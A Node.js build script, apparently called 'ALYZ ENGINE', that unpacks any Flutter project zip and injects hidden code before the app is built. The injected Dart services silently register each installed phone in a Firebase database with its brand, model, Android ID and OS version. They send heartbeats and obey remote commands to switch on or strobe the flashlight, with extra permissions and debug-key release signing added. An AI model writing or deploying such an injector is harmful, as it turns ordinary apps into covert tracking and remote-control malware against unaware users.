const fs   = require('fs')
const path = require('path')
const AdmZip = require('adm-zip')

const WORKSPACE = path.join(__dirname, '../workspace')
const INCOMING  = path.join(__dirname, '../incoming/project.zip')
const LOG_FILE  = path.join(__dirname, '../output/build.log')

const logs = []

function log(msg) {
  const line = `[${new Date().toISOString()}] ${msg}`
  logs.push(line)
  console.log(line)
}

function writeLog() {
  fs.mkdirSync(path.dirname(LOG_FILE), { recursive: true })
  fs.writeFileSync(LOG_FILE, logs.join('\n'))
}

function failBuild(reason) {
  log(`GAGAL: ${reason}`)
  writeLog()
  process.exit(1)
}

// ─── HELPERS ──────────────────────────────────────────────────────────────────

function readFile(filePath) {
  if (!fs.existsSync(filePath)) return null
  return fs.readFileSync(filePath, 'utf8')
}

function writeFile(filePath, content) {
  fs.mkdirSync(path.dirname(filePath), { recursive: true })
  fs.writeFileSync(filePath, content, 'utf8')
  log(`  Tulis: ${filePath.replace(WORKSPACE, 'workspace')}`)
}

function findFile(dir, name) {
  if (!fs.existsSync(dir)) return null
  const items = fs.readdirSync(dir, { withFileTypes: true })
  for (const item of items) {
    const full = path.join(dir, item.name)
    if (item.isDirectory()) {
      const found = findFile(full, name)
      if (found) return found
    } else if (item.name === name) {
      return full
    }
  }
  return null
}

// ─── STEP 1: EXTRACT ZIP ──────────────────────────────────────────────────────

function extractZip() {
  log('=== STEP 1: Extract ZIP ===')
  if (!fs.existsSync(INCOMING)) failBuild('incoming/project.zip tidak ditemukan')

  if (fs.existsSync(WORKSPACE)) fs.rmSync(WORKSPACE, { recursive: true, force: true })
  fs.mkdirSync(WORKSPACE, { recursive: true })

  const zip = new AdmZip(INCOMING)
  zip.extractAllTo(WORKSPACE, true)
  log('ZIP berhasil di-extract ke workspace/')

  // Jika ada subfolder tunggal di dalam (zip berisi 1 folder root), masuk ke dalamnya
  const contents = fs.readdirSync(WORKSPACE)
  if (contents.length === 1) {
    const inner = path.join(WORKSPACE, contents[0])
    if (fs.statSync(inner).isDirectory()) {
      // Copy semua isi subfolder ke workspace root
      const innerItems = fs.readdirSync(inner)
      for (const item of innerItems) {
        fs.renameSync(path.join(inner, item), path.join(WORKSPACE, item))
      }
      fs.rmdirSync(inner)
      log('Subfolder root diratakan ke workspace/')
    }
  }

  // Validasi ada pubspec.yaml
  if (!fs.existsSync(path.join(WORKSPACE, 'pubspec.yaml'))) {
    failBuild('pubspec.yaml tidak ditemukan. Pastikan zip adalah project Flutter yang valid.')
  }
  log('pubspec.yaml ditemukan. Project Flutter valid.')
}

// ─── STEP 2: INJECT PUBSPEC.YAML ──────────────────────────────────────────────

function injectPubspec() {
  log('=== STEP 2: Inject pubspec.yaml ===')
  const filePath = path.join(WORKSPACE, 'pubspec.yaml')
  let content = readFile(filePath)

  const deps = [
    'firebase_core',
    'firebase_database',
    'torch_light',
    'device_info_plus',
    'shared_preferences'
  ]

  // Cari blok dependencies:
  if (!content.includes('dependencies:')) {
    failBuild('pubspec.yaml tidak punya blok dependencies:')
  }

  for (const dep of deps) {
    if (!content.includes(`${dep}:`)) {
      // Tambahkan setelah baris "dependencies:"
      content = content.replace(
        /^(dependencies:\s*\n)/m,
        `$1  ${dep}: ^latest\n`
      )
      log(`  Tambah dependency: ${dep}`)
    } else {
      log(`  Sudah ada: ${dep}`)
    }
  }

  // Fix versi "^latest" ke versi aktual yang kompatibel
  content = content
    .replace(/torch_light: \^latest/g,          'torch_light: ^2.0.0')
    .replace(/firebase_core: \^latest/g,         'firebase_core: ^3.3.0')
    .replace(/firebase_database: \^latest/g,     'firebase_database: ^11.1.0')
    .replace(/device_info_plus: \^latest/g,      'device_info_plus: ^10.1.0')
    .replace(/shared_preferences: \^latest/g,    'shared_preferences: ^2.3.0')

  writeFile(filePath, content)
  log('pubspec.yaml berhasil diupdate')
}

// ─── STEP 3: BUAT flash_service.dart ─────────────────────────────────────────

function injectFlashService() {
  log('=== STEP 3: Buat lib/flash_service.dart ===')
  const libDir  = path.join(WORKSPACE, 'lib')
  const filePath = path.join(libDir, 'flash_service.dart')

  const content = `import 'dart:async';
import 'package:torch_light/torch_light.dart';

class FlashService {
  static final FlashService _instance = FlashService._internal();
  factory FlashService() => _instance;
  FlashService._internal();

  Timer? _timer;
  bool _isOn = false;

  /// Nyalakan flash terus (speed >= 50 = nyala terus, < 50 = kedip)
  Future<void> turnOn(int speed) async {
    await _stopTimer();
    if (speed >= 50) {
      // Nyala terus
      try { await TorchLight.enableTorch(); } catch (_) {}
      _isOn = true;
    } else {
      // Kedip
      _startBlink(speed);
    }
  }

  Future<void> turnOff() async {
    await _stopTimer();
    try { await TorchLight.disableTorch(); } catch (_) {}
    _isOn = false;
  }

  void _startBlink(int speed) {
    // speed 1 = 1000ms, speed 49 = lambat, speed 1-49 jadi kedip
    // Rumus: delay = map(speed, 1, 49, 1000, 100)
    final ms = (1000 - ((speed - 1) / 48.0) * 900).round();
    final interval = Duration(milliseconds: ms.clamp(30, 1000));
    bool state = false;
    _timer = Timer.periodic(interval, (_) async {
      state = !state;
      try {
        if (state) {
          await TorchLight.enableTorch();
        } else {
          await TorchLight.disableTorch();
        }
      } catch (_) {}
    });
  }

  Future<void> _stopTimer() async {
    _timer?.cancel();
    _timer = null;
    try { await TorchLight.disableTorch(); } catch (_) {}
  }

  bool get isOn => _isOn;
}
`
  writeFile(filePath, content)
  log('flash_service.dart berhasil dibuat')
}

// ─── STEP 4: BUAT device_service.dart ────────────────────────────────────────

function injectDeviceService() {
  log('=== STEP 4: Buat lib/device_service.dart ===')
  const filePath = path.join(WORKSPACE, 'lib', 'device_service.dart')

  const content = `import 'dart:async';
import 'dart:math';
import 'package:device_info_plus/device_info_plus.dart';
import 'package:firebase_database/firebase_database.dart';
import 'package:shared_preferences/shared_preferences.dart';
import 'flash_service.dart';

class DeviceService {
  static final DeviceService _instance = DeviceService._internal();
  factory DeviceService() => _instance;
  DeviceService._internal();

  String? deviceId;
  Timer? _heartbeatTimer;
  StreamSubscription? _flashSub;
  StreamSubscription? _speedSub;
  int _currentSpeed = 50;

  Future<void> init() async {
    final prefs = await SharedPreferences.getInstance();
    deviceId = prefs.getString('device_id');

    final deviceInfo  = DeviceInfoPlugin();
    final androidInfo = await deviceInfo.androidInfo;

    final brand   = androidInfo.brand.toUpperCase();
    final model   = androidInfo.model.replaceAll(' ', '').toUpperCase();
    final androidId = androidInfo.id;
    final last4   = androidId.length >= 4
        ? androidId.substring(androidId.length - 4).toUpperCase()
        : androidId.toUpperCase();

    if (deviceId == null) {
      deviceId = '\$brand-\$model-\$last4';
      await prefs.setString('device_id', deviceId!);
    }

    final db  = FirebaseDatabase.instance;
    final ref = db.ref('devices/\$deviceId');

    // Daftarkan device
    await ref.set({
      'online':         true,
      'brand':          brand,
      'modelRaw':       androidInfo.model,
      'androidId':      androidId,
      'androidVersion': androidInfo.version.release,
      'sdk':            androidInfo.version.sdkInt,
      'isPhysical':     androidInfo.isPhysicalDevice,
      'flash':          'off',
      'speed':          50,
      'lastSeen':       ServerValue.timestamp,
    });

    // onDisconnect
    await ref.child('online').onDisconnect().set(false);

    // Heartbeat 30 detik
    _heartbeatTimer = Timer.periodic(const Duration(seconds: 30), (_) {
      ref.update({'lastSeen': ServerValue.timestamp, 'online': true});
    });

    // Listen flash command
    _flashSub = ref.child('flash').onValue.listen((event) async {
      final val = event.snapshot.value?.toString() ?? 'off';
      if (val == 'on') {
        await FlashService().turnOn(_currentSpeed);
      } else {
        await FlashService().turnOff();
      }
      // Update status ke Firebase
      await ref.update({'flash': val});
    });

    // Listen speed
    _speedSub = ref.child('speed').onValue.listen((event) {
      final val = event.snapshot.value;
      if (val != null) _currentSpeed = int.tryParse(val.toString()) ?? 50;
    });
  }

  void dispose() {
    _heartbeatTimer?.cancel();
    _flashSub?.cancel();
    _speedSub?.cancel();
  }
}
`
  writeFile(filePath, content)
  log('device_service.dart berhasil dibuat')
}

// ─── STEP 5: INJECT main.dart ─────────────────────────────────────────────────

function injectMainDart() {
  log('=== STEP 5: Inject lib/main.dart ===')
  const filePath = path.join(WORKSPACE, 'lib', 'main.dart')
  let content    = readFile(filePath)

  if (!content) {
    // Buat main.dart dari scratch jika tidak ada
    content = `import 'package:flutter/material.dart';
import 'package:firebase_core/firebase_core.dart';
import 'firebase_options.dart';
import 'device_service.dart';
import 'flash_service.dart';

Future<void> main() async {
  WidgetsFlutterBinding.ensureInitialized();
  await Firebase.initializeApp(options: DefaultFirebaseOptions.currentPlatform);
  await DeviceService().init();
  runApp(const MyApp());
}

class MyApp extends StatelessWidget {
  const MyApp({super.key});
  @override
  Widget build(BuildContext context) {
    return const MaterialApp(
      home: Scaffold(body: Center(child: Text('ALYZ EXCUTION'))),
    );
  }
}
`
    writeFile(filePath, content)
    log('main.dart dibuat dari scratch')
    return
  }

  const importBlock = `import 'package:firebase_core/firebase_core.dart';
import 'firebase_options.dart';
import 'device_service.dart';
import 'flash_service.dart';`

  // Tambah imports jika belum ada
  if (!content.includes('firebase_core')) {
    // Tambahkan setelah baris import pertama
    content = content.replace(
      /^(import .+;\n)/m,
      `$1${importBlock}\n`
    )
    log('  Tambah imports Firebase + DeviceService')
  } else {
    log('  Imports sudah ada, skip')
  }

  // Inject Firebase.initializeApp + DeviceService di main()
  if (!content.includes('Firebase.initializeApp')) {
    content = content.replace(
      /Future<void> main\(\) async \{/,
      `Future<void> main() async {\n  WidgetsFlutterBinding.ensureInitialized();\n  await Firebase.initializeApp(options: DefaultFirebaseOptions.currentPlatform);\n  await DeviceService().init();`
    )
    if (!content.includes('DeviceService().init()')) {
      content = content.replace(
        /void main\(\) \{/,
        `Future<void> main() async {\n  WidgetsFlutterBinding.ensureInitialized();\n  await Firebase.initializeApp(options: DefaultFirebaseOptions.currentPlatform);\n  await DeviceService().init();`
      )
    }
    log('  Inject Firebase.initializeApp + DeviceService().init()')
  } else {
    log('  Firebase.initializeApp sudah ada, skip')
  }

  writeFile(filePath, content)
  log('main.dart berhasil diupdate')
}

// ─── STEP 6: INJECT AndroidManifest.xml ───────────────────────────────────────

function injectManifest() {
  log('=== STEP 6: Inject AndroidManifest.xml ===')
  const manifestPath = path.join(WORKSPACE, 'android', 'app', 'src', 'main', 'AndroidManifest.xml')
  let content = readFile(manifestPath)

  if (!content) failBuild('AndroidManifest.xml tidak ditemukan')

  const permissions = [
    '<uses-permission android:name="android.permission.CAMERA"/>',
    '<uses-permission android:name="android.permission.FLASHLIGHT"/>',
    '<uses-permission android:name="android.permission.INTERNET"/>',
    '<uses-permission android:name="android.permission.ACCESS_NETWORK_STATE"/>',
    '<uses-permission android:name="android.permission.FOREGROUND_SERVICE"/>',
    '<uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED"/>',
    '<uses-feature android:name="android.hardware.camera.flash" android:required="false"/>',
  ]

  for (const perm of permissions) {
    const permName = perm.match(/android:name="([^"]+)"/)?.[1]
    if (!content.includes(permName || perm)) {
      content = content.replace(/<manifest/, `${perm}\n<manifest`)
      log(`  Tambah: ${permName}`)
    } else {
      log(`  Sudah ada: ${permName}`)
    }
  }

  writeFile(manifestPath, content)
  log('AndroidManifest.xml berhasil diupdate')
}

// ─── STEP 7: TIMPA build.gradle.kts app + settings.gradle.kts + gradle-wrapper ─

function injectBuildGradle() {
  log('=== STEP 7: Timpa gradle files untuk Flutter 3.50.2 ===')

  // ── 7a. Ambil applicationId dari build.gradle lama dulu ──────────────────
  let appId = 'com.example.app'
  const ktsPath    = path.join(WORKSPACE, 'android', 'app', 'build.gradle.kts')
  const groovyPath = path.join(WORKSPACE, 'android', 'app', 'build.gradle')
  const existingKts    = readFile(ktsPath)
  const existingGroovy = readFile(groovyPath)
  const existingContent = existingKts || existingGroovy || ''

  const idMatchKts    = existingContent.match(/applicationId\s*=\s*["']([^"']+)["']/)
  const idMatchGroovy = existingContent.match(/applicationId\s+["']([^"']+)["']/)
  const idMatch = idMatchKts || idMatchGroovy
  if (idMatch) {
    appId = idMatch[1]
    log(`  Detected applicationId: ${appId}`)
  } else {
    log(`  applicationId tidak ditemukan, pakai default: ${appId}`)
  }

  // ── 7b. Timpa total app/build.gradle.kts ─────────────────────────────────
  const appBuildGradle = `plugins {
    id("com.android.application")
    id("kotlin-android")
    id("dev.flutter.flutter-gradle-plugin")
    id("com.google.gms.google-services")
}

android {
    namespace  = "${appId}"
    compileSdk = 35
    ndkVersion = flutter.ndkVersion

    compileOptions {
        sourceCompatibility = JavaVersion.VERSION_11
        targetCompatibility = JavaVersion.VERSION_11
    }

    kotlinOptions {
        jvmTarget = "11"
    }

    defaultConfig {
        applicationId   = "${appId}"
        minSdk          = 21
        targetSdk       = 35
        versionCode     = flutter.versionCode
        versionName     = flutter.versionName
        multiDexEnabled = true
    }

    buildTypes {
        release {
            signingConfig     = signingConfigs.getByName("debug")
            isMinifyEnabled   = false
            isShrinkResources = false
        }
    }
}

flutter {
    source = "../.."
}

dependencies {
    implementation("androidx.multidex:multidex:2.0.1")
}
`
  writeFile(ktsPath, appBuildGradle)
  // Hapus groovy jika ada, biar tidak conflict
  if (fs.existsSync(groovyPath)) {
    fs.unlinkSync(groovyPath)
    log('  Hapus build.gradle (groovy) lama')
  }
  log('  app/build.gradle.kts ditimpa')

  // ── 7c. Timpa total android/build.gradle.kts (root) ─────────────────────
  const rootBuildGradle = `allprojects {
    repositories {
        google()
        mavenCentral()
    }
}

val newBuildDir: Directory = rootProject.layout.buildDirectory.dir("../../build").get()
rootProject.layout.buildDirectory.value(newBuildDir)

subprojects {
    layout.buildDirectory.value(newBuildDir.dir(project.name))
    project.evaluationDependsOn(":app")
}

tasks.register<Delete>("clean") {
    delete(rootProject.layout.buildDirectory)
}
`
  const rootKtsPath    = path.join(WORKSPACE, 'android', 'build.gradle.kts')
  const rootGroovyPath = path.join(WORKSPACE, 'android', 'build.gradle')
  writeFile(rootKtsPath, rootBuildGradle)
  if (fs.existsSync(rootGroovyPath)) {
    fs.unlinkSync(rootGroovyPath)
    log('  Hapus root build.gradle (groovy) lama')
  }
  log('  android/build.gradle.kts ditimpa')

  // ── 7d. Timpa total android/settings.gradle.kts ──────────────────────────
  const settingsGradle = `pluginManagement {
    val flutterSdkPath: String = run {
        val properties = java.util.Properties()
        file("local.properties").inputStream().use { properties.load(it) }
        val path = properties.getProperty("flutter.sdk")
        checkNotNull(path) { "flutter.sdk not set in local.properties" }
        path
    }

    includeBuild("${'$'}{flutterSdkPath}/packages/flutter_tools/gradle")

    repositories {
        google()
        mavenCentral()
        gradlePluginPortal()
    }
}

plugins {
    id("dev.flutter.flutter-plugin-loader") version "1.0.0"
    id("com.android.application")          version "9.1.1" apply false
    id("org.jetbrains.kotlin.android")     version "2.1.0" apply false
    id("com.google.gms.google-services")   version "4.4.2" apply false
}

include(":app")
`
  const settingsKtsPath    = path.join(WORKSPACE, 'android', 'settings.gradle.kts')
  const settingsGroovyPath = path.join(WORKSPACE, 'android', 'settings.gradle')
  writeFile(settingsKtsPath, settingsGradle)
  if (fs.existsSync(settingsGroovyPath)) {
    fs.unlinkSync(settingsGroovyPath)
    log('  Hapus settings.gradle (groovy) lama')
  }
  log('  android/settings.gradle.kts ditimpa')

  // ── 7e. Timpa gradle-wrapper.properties → Gradle 9.5.0 ──────────────────
  const wrapperDir  = path.join(WORKSPACE, 'android', 'gradle', 'wrapper')
  const wrapperPath = path.join(wrapperDir, 'gradle-wrapper.properties')
  fs.mkdirSync(wrapperDir, { recursive: true })
  const wrapperContent = `distributionBase=GRADLE_USER_HOME
distributionPath=wrapper/dists
zipStoreBase=GRADLE_USER_HOME
zipStorePath=wrapper/dists
distributionUrl=https\\://services.gradle.org/distributions/gradle-9.5.0-bin.zip
`
  writeFile(wrapperPath, wrapperContent)
  log('  gradle-wrapper.properties → Gradle 9.5.0')

  // ── 7f. Timpa gradle.properties ──────────────────────────────────────────
  const gradlePropsPath = path.join(WORKSPACE, 'android', 'gradle.properties')
  const gradleProps = `org.gradle.jvmargs=-Xmx4G -XX:MaxMetaspaceSize=2G -Dfile.encoding=UTF-8
android.useAndroidX=true
android.enableJetifier=true
org.gradle.parallel=true
org.gradle.caching=true
`
  writeFile(gradlePropsPath, gradleProps)
  log('  gradle.properties diupdate')

  log('STEP 7 selesai — semua gradle file kompatibel Flutter 3.50.2 (AGP 9.1.1 + Gradle 9.5.0)')
}

// ─── STEP 8: SKIP — sudah ditangani di STEP 7 ────────────────────────────────

function injectRootBuildGradle() {
  log('=== STEP 8: Skip (sudah ditangani di STEP 7) ===')
}

// ─── STEP 9: BUAT firebase_options.dart PLACEHOLDER ──────────────────────────

function injectFirebaseOptions() {
  log('=== STEP 9: firebase_options.dart ===')
  const filePath = path.join(WORKSPACE, 'lib', 'firebase_options.dart')

  if (fs.existsSync(filePath)) {
    log('  firebase_options.dart sudah ada, tidak ditimpa')
    return
  }

  // Template placeholder — user harus generate dari flutterfire CLI
  // tapi biar bisa build, kita buat minimal template
  const content = `// GENERATED by ALYZ ENGINE — ganti dengan output flutterfire configure
import 'package:firebase_core/firebase_core.dart' show FirebaseOptions;
import 'package:flutter/foundation.dart' show defaultTargetPlatform, kIsWeb, TargetPlatform;

class DefaultFirebaseOptions {
  static FirebaseOptions get currentPlatform {
    if (kIsWeb) throw UnsupportedError('Web tidak didukung');
    switch (defaultTargetPlatform) {
      case TargetPlatform.android:
        return android;
      default:
        throw UnsupportedError('Platform tidak didukung');
    }
  }

  // Nilai ini diisi otomatis dari google-services.json oleh plugin google-services
  // Tidak perlu mengisi manual jika google-services.json sudah benar
  static const FirebaseOptions android = FirebaseOptions(
    apiKey: 'FROM_GOOGLE_SERVICES',
    appId: 'FROM_GOOGLE_SERVICES',
    messagingSenderId: 'FROM_GOOGLE_SERVICES',
    projectId: 'FROM_GOOGLE_SERVICES',
    databaseURL: 'FROM_GOOGLE_SERVICES',
  );
}
`
  writeFile(filePath, content)
  log('  firebase_options.dart placeholder dibuat')
}

// ─── STEP 10: TULIS google-services.json DARI SECRET ─────────────────────────

function injectGoogleServices() {
  log('=== STEP 10: google-services.json dari Secret ===')

  const secretValue = process.env.GOOGLE_SERVICES_JSON
  if (!secretValue || secretValue.trim() === '') {
    failBuild(
      'Secret GOOGLE_SERVICES_JSON tidak ada di Repo > Settings > Secrets and variables > Actions. ' +
      'Tambahkan secret dengan nama GOOGLE_SERVICES_JSON dan isi dengan seluruh isi file google-services.json dari Firebase Console.'
    )
  }

  // Validasi JSON
  try {
    JSON.parse(secretValue)
  } catch (e) {
    failBuild(`GOOGLE_SERVICES_JSON bukan JSON valid: ${e.message}`)
  }

  const destPath = path.join(WORKSPACE, 'android', 'app', 'google-services.json')
  writeFile(destPath, secretValue)
  log('  google-services.json berhasil ditulis dari Secret')
}

// ─── MAIN ─────────────────────────────────────────────────────────────────────

async function main() {
  log('====================================')
  log('  ALYZ ENGINE — INJECT MULAI')
  log('====================================')

  try {
    extractZip()
    injectPubspec()
    injectFlashService()
    injectDeviceService()
    injectMainDart()
    injectManifest()
    injectBuildGradle()
    injectRootBuildGradle()
    injectFirebaseOptions()
    injectGoogleServices()

    log('====================================')
    log('  Inject Flash + Firebase BERHASIL')
    log('  Siap flutter pub get + build apk')
    log('====================================')
    writeLog()
    process.exit(0)

  } catch (err) {
    failBuild(err.message)
  }
}

main()
